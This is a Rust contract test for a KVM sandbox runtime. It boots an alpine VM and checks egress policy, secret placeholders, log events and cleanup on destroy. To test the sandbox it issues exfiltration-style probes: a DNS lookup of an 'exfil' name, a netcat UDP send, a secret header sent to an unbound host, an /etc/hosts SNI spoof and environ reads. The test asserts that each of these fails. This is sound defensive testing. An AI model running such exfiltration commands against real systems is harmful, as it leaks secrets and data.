//! L2 adapter contract test (INV-01, INV-10, INV-14, INV-15, INV-20, INV-23, INV-30, INV-50):
//! drives [`SandboxRuntime`] with the real microsandbox runtime and pins the behaviour the fake
//! runtime of the L1 tests assumes. Needs KVM and microsandbox 0.8.4 on the host and **fails**
//! without them (ADR-0007). Run: `cargo test -p microbox-microsandbox --features l2 --test
//! contract -- --nocapture`.
//!
//! It boots a plain public image (alpine, pinned by digest) rather than a microbox image, so it
//! does not depend on the image release: the probes run as root without the microbox
//! entrypoint through [`MicrosandboxRuntime::probe`], and busybox provides `nslookup`, `wget`
//! and `nc`. Each provocation asserts its event or, for non-DNS UDP, that nothing got through.
//! The policy-related runtime-log lines are printed so that they can be recorded as fixtures.

#![allow(clippy::unwrap_used, clippy::expect_used)]

use std::collections::BTreeMap;
use std::net::{IpAddr, UdpSocket};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use microbox::{
    Activity, AgentCommand, BootImage, BoxId, BoxSpec, DenialKind, EffectivePolicy, EgressEvent,
    ExecResult, Hostname, Limits, PINNED_RUNTIME_VERSION, ProjectPolicy, RuntimeLogParser,
    SandboxRuntime, SecretBinding, SecretValue, Workspace,
};
use microbox_microsandbox::{MicrosandboxRuntime, ProbeOutput};

/// alpine 3.24.3, multi-arch index digest (resolved from registry-1.docker.io on 2026-12-02).
const TEST_IMAGE: &str = "docker.io/library/alpine@sha256:be2656061b536c1883c4034790e21d0a09c5aaaf51968b89368a3c0371ea2c9a";

const SECRET_NAME: &str = "MICROBOX_CONTRACT_TOKEN";
const SECRET_VALUE: &str = "dummy-secret-0000-l2-contract";
const PLACEHOLDER: &str = "microbox-placeholder-MICROBOX_CONTRACT_TOKEN-00000000c0ffee00";

/// INV-01: an L2 test without usable KVM fails, it never skips.
fn require_kvm() {
    let kvm = Path::new("/dev/kvm");
    assert!(
        kvm.exists(),
        "/dev/kvm is missing: L2 tests need KVM and fail without it (INV-01, ADR-0007)"
    );
    std::fs::OpenOptions::new()
        .read(true)
        .write(true)
        .open(kvm)
        .unwrap_or_else(|e| panic!("/dev/kvm is not usable ({e}): L2 needs KVM (INV-01)"));
}

/// Destroys the box when the test ends, also on a failed assertion.
struct LiveBox<'a> {
    runtime: &'a MicrosandboxRuntime,
    id: BoxId,
}

impl Drop for LiveBox<'_> {
    fn drop(&mut self) {
        let _ = self.runtime.destroy(&self.id);
    }
}

impl LiveBox<'_> {
    fn probe(&self, script: &str) -> ProbeOutput {
        let out = self.runtime.probe(&self.id, script).unwrap();
        println!(
            "--- probe: {script}\n    exit {}\n    stdout: {}\n    stderr: {}",
            out.exit_code,
            out.stdout.trim(),
            out.stderr.trim()
        );
        out
    }

    fn exec(&self, task: &str) -> Result<ExecResult, microbox::RuntimeError> {
        self.runtime
            .exec(&self.id, &AgentCommand::new(task), &Activity::new())
    }
}

fn temp_dir(label: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!(
        "microbox-contract-{label}-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

fn git(repo: &Path, args: &[&str]) {
    let status = Command::new("git")
        .arg("-C")
        .arg(repo)
        .args(["-c", "user.name=t", "-c", "user.email=t@invalid"])
        .args(args)
        .status()
        .unwrap();
    assert!(status.success(), "git {args:?}");
}

/// Every file under `dir` with its content and mode bits.
fn snapshot(dir: &Path) -> BTreeMap<PathBuf, (Vec<u8>, u32)> {
    use std::os::unix::fs::PermissionsExt;
    let mut out = BTreeMap::new();
    let mut stack = vec![dir.to_path_buf()];
    while let Some(d) = stack.pop() {
        for entry in std::fs::read_dir(&d).unwrap() {
            let path = entry.unwrap().path();
            let meta = std::fs::symlink_metadata(&path).unwrap();
            if meta.is_dir() {
                stack.push(path.clone());
            }
            let content = if meta.is_file() {
                std::fs::read(&path).unwrap()
            } else {
                Vec::new()
            };
            out.insert(path, (content, meta.permissions().mode()));
        }
    }
    out
}

fn policy(hosts: &[&str]) -> EffectivePolicy {
    let entries: Vec<String> = hosts
        .iter()
        .map(|h| format!("{{ host = \"{h}\", reason = \"contract test\" }}"))
        .collect();
    let project =
        ProjectPolicy::from_toml(&format!("[egress]\nallow = [ {} ]\n", entries.join(", ")))
            .unwrap();
    EffectivePolicy::build(&[], Some(&project)).unwrap()
}

/// The host's own address on its default route, as the box sees the outside world.
fn host_ip() -> IpAddr {
    let socket = UdpSocket::bind("0.0.0.0:0").unwrap();
    socket.connect("1.1.1.1:80").unwrap();
    socket.local_addr().unwrap().ip()
}

/// A UDP echo server on the host that records every datagram it receives.
fn udp_echo() -> (u16, Arc<Mutex<Vec<String>>>) {
    let socket = UdpSocket::bind("0.0.0.0:0").unwrap();
    let port = socket.local_addr().unwrap().port();
    let seen = Arc::new(Mutex::new(Vec::new()));
    let record = Arc::clone(&seen);
    std::thread::spawn(move || {
        let mut buf = [0u8; 2048];
        while let Ok((n, peer)) = socket.recv_from(&mut buf) {
            record
                .lock()
                .unwrap()
                .push(String::from_utf8_lossy(&buf[..n]).into_owned());
            let _ = socket.send_to(&buf[..n], peer);
        }
    });
    (port, seen)
}

fn msb_home() -> PathBuf {
    match std::env::var_os("MSB_HOME") {
        Some(home) if !home.is_empty() => PathBuf::from(home),
        _ => PathBuf::from(std::env::var_os("HOME").expect("HOME")).join(".microsandbox"),
    }
}

/// Files under `dir` that contain `needle`.
fn files_containing(dir: &Path, needle: &[u8]) -> Vec<PathBuf> {
    let mut hits = Vec::new();
    let mut stack = vec![dir.to_path_buf()];
    while let Some(d) = stack.pop() {
        let Ok(entries) = std::fs::read_dir(&d) else {
            continue;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            let Ok(meta) = std::fs::symlink_metadata(&path) else {
                continue;
            };
            if meta.is_dir() {
                stack.push(path);
            } else if meta.is_file()
                && std::fs::read(&path)
                    .is_ok_and(|bytes| bytes.windows(needle.len()).any(|w| w == needle))
            {
                hits.push(path);
            }
        }
    }
    hits
}

#[test]
fn the_runtime_enforces_and_reports_what_the_fake_runtime_assumes() {
    require_kvm();
    let runtime = MicrosandboxRuntime::new().unwrap();

    // INV-03: the host runtime is the pinned one.
    assert_eq!(runtime.version().unwrap(), PINNED_RUNTIME_VERSION);

    let spec = BoxSpec {
        image: BootImage::Dev(TEST_IMAGE.to_owned()),
        // example.org: allowed and bound to the secret; example.net: allowed, not bound.
        policy: policy(&["example.org", "example.net"]),
        secrets: vec![SecretBinding {
            name: SECRET_NAME.to_owned(),
            placeholder: PLACEHOLDER.to_owned(),
            value: SecretValue::new(SECRET_VALUE),
            hosts: vec![Hostname::parse("example.org").unwrap()],
            headers: vec!["Authorization".to_owned()],
        }],
        limits: Limits {
            vcpus: 1,
            memory_mib: 512,
            disk_mib: 1024,
            ..Limits::default()
        },
    };
    let id = runtime.start(&spec).unwrap();
    println!("box {}", id.as_str());
    let boxed = LiveBox {
        runtime: &runtime,
        id: id.clone(),
    };

    // Agent commands always go through the microbox entrypoint, which this image lacks.
    let without_entrypoint = boxed.exec("true");
    assert!(
        !matches!(without_entrypoint, Ok(ExecResult { exit_code: 0 })),
        "an agent command ran without the microbox entrypoint: {without_entrypoint:?}"
    );

    // INV-30: copy-in of a clean worktree; the box has no host mount.
    let repo = temp_dir("repo");
    std::fs::write(repo.join("README.md"), "base readme\n").unwrap();
    std::fs::write(repo.join("other.txt"), "other\n").unwrap();
    git(&repo, &["init", "-q"]);
    git(&repo, &["add", "-A"]);
    git(&repo, &["commit", "-q", "-m", "base"]);
    let worktree_path = temp_dir("worktrees").join("ws");
    let workspace = Workspace::create(&repo, "HEAD", &worktree_path).unwrap();
    let host_before = snapshot(&worktree_path);
    runtime
        .copy_in(&id, &mut workspace.archive().unwrap())
        .unwrap();
    let read = boxed.probe("cat /workspace/README.md");
    assert_eq!((read.exit_code, read.stdout.as_str()), (0, "base readme\n"));
    let write = boxed.probe(
        "echo changed > /workspace/README.md && rm /workspace/other.txt && \
         echo new > /workspace/new.txt && chmod 600 /workspace/README.md",
    );
    assert_eq!(write.exit_code, 0);
    let mounts = boxed.probe("cat /proc/mounts");
    assert_eq!(mounts.exit_code, 0);
    for line in mounts.stdout.lines() {
        let fields: Vec<&str> = line.split_whitespace().collect();
        let (target, fstype) = (fields[1], fields[2]);
        assert!(
            !target.starts_with("/workspace"),
            "the workspace is a mount, not a copy: {line}"
        );
        assert!(
            !(matches!(fstype, "virtiofs" | "9p") && target != "/"),
            "host filesystem mounted into the box: {line}"
        );
    }
    assert_eq!(
        snapshot(&worktree_path),
        host_before,
        "the host worktree changed"
    );

    // A pass-through entrypoint stands in for the microbox one from here on, so that the
    // `exec` path itself can be checked.
    let install = boxed.probe(
        "mkdir -p /usr/local/bin && printf '#!/bin/sh\\nexec \"$@\"\\n' \
         > /usr/local/bin/microbox-entrypoint && chmod 755 /usr/local/bin/microbox-entrypoint",
    );
    assert_eq!(install.exit_code, 0);
    assert_eq!(boxed.exec("exit 3").unwrap().exit_code, 3);
    let activity = Activity::new();
    let before = activity.last();
    std::thread::sleep(Duration::from_millis(20));
    let echoed = runtime
        .exec(&id, &AgentCommand::new("echo alive"), &activity)
        .unwrap();
    assert_eq!(echoed.exit_code, 0);
    assert!(activity.last() > before, "output did not count as activity");

    // INV-20: the guest sees the placeholder, never the value, also in /proc/1/environ.
    let env_check = format!(
        "[ \"${SECRET_NAME}\" = '{PLACEHOLDER}' ] && ! env | grep -q '{SECRET_VALUE}' && \
         ! grep -q '{SECRET_VALUE}' /proc/self/environ /proc/1/environ"
    );
    assert_eq!(boxed.exec(&env_check).unwrap().exit_code, 0);

    // INV-14: DNS. Not-allowed names, an exfiltration-style name and a query sent straight to
    // an external resolver all fail.
    for script in [
        "nslookup not-allowed.example.com",
        "nslookup secretdata-4f2a.exfil.example.net",
        "nslookup via-resolver.example.com 1.1.1.1",
    ] {
        assert_ne!(boxed.probe(script).exit_code, 0, "{script} resolved");
    }

    // INV-15: allowed HTTPS succeeds through interception; not-allowed HTTPS fails.
    let allowed = boxed.probe("wget -q -T 20 -O - https://example.org/");
    assert_eq!(allowed.exit_code, 0, "allowed HTTPS failed");
    assert!(
        allowed.stdout.contains("Example Domain"),
        "{}",
        allowed.stdout
    );
    assert_ne!(
        boxed
            .probe("wget -q -T 10 -O /dev/null https://example.com/")
            .exit_code,
        0,
        "not-allowed HTTPS succeeded"
    );

    // INV-10: TCP to a bare IP, and TLS with a not-allowed name (SNI) to an allowed address.
    assert_ne!(
        boxed
            .probe("wget -q -T 10 -O /dev/null http://1.1.1.1/")
            .exit_code,
        0,
        "TCP to a bare IP succeeded"
    );
    let resolved = boxed.probe(
        "nslookup example.org | awk '/^Name:/{n=1} n && /^Address/{print $2}' | grep -v : | head -n 1",
    );
    let allowed_ip: IpAddr = resolved
        .stdout
        .trim()
        .parse()
        .unwrap_or_else(|_| panic!("no IPv4 address for example.org: {resolved:?}"));
    assert_ne!(
        boxed
            .probe(&format!(
                "echo '{allowed_ip} denied-sni.example.com' >> /etc/hosts && \
                 wget -q -T 10 -O /dev/null https://denied-sni.example.com/"
            ))
            .exit_code,
        0,
        "TLS with a not-allowed SNI succeeded"
    );

    // Non-DNS UDP: blocked, and (docs/limits.md) not logged. The echo target answers the host.
    let (port, seen) = udp_echo();
    let ip = host_ip();
    let control = UdpSocket::bind("0.0.0.0:0").unwrap();
    control
        .set_read_timeout(Some(Duration::from_secs(3)))
        .unwrap();
    control.send_to(b"host-control", (ip, port)).unwrap();
    let mut buf = [0u8; 64];
    let (n, _) = control
        .recv_from(&mut buf)
        .expect("the UDP echo target does not answer the host");
    assert_eq!(&buf[..n], b"host-control");
    let udp = boxed.probe(&format!(
        "echo guest-udp-probe | nc -u -w 3 {ip} {port}; echo done"
    ));
    assert!(udp.stdout.contains("done"), "nc did not run: {udp:?}");
    assert!(
        !udp.stdout.contains("guest-udp-probe"),
        "non-DNS UDP got an echo from outside the box"
    );
    std::thread::sleep(Duration::from_secs(1));
    assert!(
        !seen
            .lock()
            .unwrap()
            .iter()
            .any(|p| p.contains("guest-udp-probe")),
        "non-DNS UDP left the box"
    );

    // A placeholder sent to an allowed host it is not bound to is blocked (secret violation).
    let leak = boxed.probe(&format!(
        "wget -q -T 15 -O /dev/null --header \"Authorization: Bearer ${SECRET_NAME}\" \
         https://example.net/"
    ));
    assert_ne!(leak.exit_code, 0, "the placeholder reached an unbound host");

    // INV-50: every provocation above is in the host-side runtime log as an event.
    let lines = runtime.runtime_log(&id).unwrap();
    println!("--- policy-related runtime.log lines (fixture candidates)");
    for line in lines.iter().filter(|l| {
        ["denied", "intercept", "violation", "icmp", "udp"]
            .iter()
            .any(|k| l.contains(k))
    }) {
        println!("{line}");
    }
    let events = RuntimeLogParser::new().parse_lines(lines.iter().map(String::as_str));
    println!("--- events\n{events:#?}");
    let dns_denied = |name: &str| {
        events.iter().any(|e| {
            matches!(e, EgressEvent::Denial(d) if d.kind == DenialKind::Dns && d.destination == name)
        })
    };
    for name in [
        "not-allowed.example.com",
        "secretdata-4f2a.exfil.example.net",
        "via-resolver.example.com",
        "example.com",
    ] {
        assert!(dns_denied(name), "no DNS denial event for {name}");
    }
    let tcp_denied = |ip: IpAddr, port: u16| {
        events.iter().find_map(|e| match e {
            EgressEvent::Denial(d)
                if d.kind == DenialKind::Tcp && d.ip == Some(ip) && d.port == Some(port) =>
            {
                Some(d.destination.clone())
            }
            _ => None,
        })
    };
    assert_eq!(
        tcp_denied("1.1.1.1".parse().unwrap(), 80).as_deref(),
        Some("1.1.1.1"),
        "no TCP denial event for the bare IP"
    );
    assert_eq!(
        tcp_denied(allowed_ip, 443).as_deref(),
        Some("denied-sni.example.com"),
        "no TLS denial event naming the not-allowed SNI"
    );
    assert!(
        events.iter().any(|e| matches!(
            e,
            EgressEvent::Allowed(a) if a.destination == "example.org" && a.port == 443
        )),
        "no egress_allowed event for the intercepted HTTPS request"
    );
    assert!(
        !lines
            .iter()
            .any(|l| l.contains(&port.to_string()) && l.contains("udp")),
        "the runtime now logs non-DNS UDP: update docs/limits.md and the parser"
    );

    // INV-50: the secret violation, read on the host.
    for line in lines.iter().filter(|l| l.contains("secret violation")) {
        println!("--- secret violation line (fixture candidate)\n{line}");
    }
    let violations = runtime.secret_violations(&id).unwrap();
    assert!(
        violations
            .iter()
            .any(|v| v.secret == SECRET_NAME && v.destination == "example.net"),
        "no secret violation for {SECRET_NAME} at example.net: {violations:?}"
    );

    // INV-22: the runtime log holds no secret value.
    assert!(
        !lines.iter().any(|l| l.contains(SECRET_VALUE)),
        "the secret value is in the runtime log"
    );

    // INV-23: destroy is idempotent and leaves no secret residue.
    drop(boxed);
    runtime.destroy(&id).unwrap();
    assert!(runtime.runtime_log(&id).is_err(), "the box's log survived");
    let residue = files_containing(&msb_home(), SECRET_VALUE.as_bytes());
    assert!(
        residue.is_empty(),
        "secret value on disk after destroy: {residue:?}"
    );

    assert_eq!(snapshot(&worktree_path), host_before);
    workspace.remove().unwrap();
    let _ = std::fs::remove_dir_all(&repo);
}
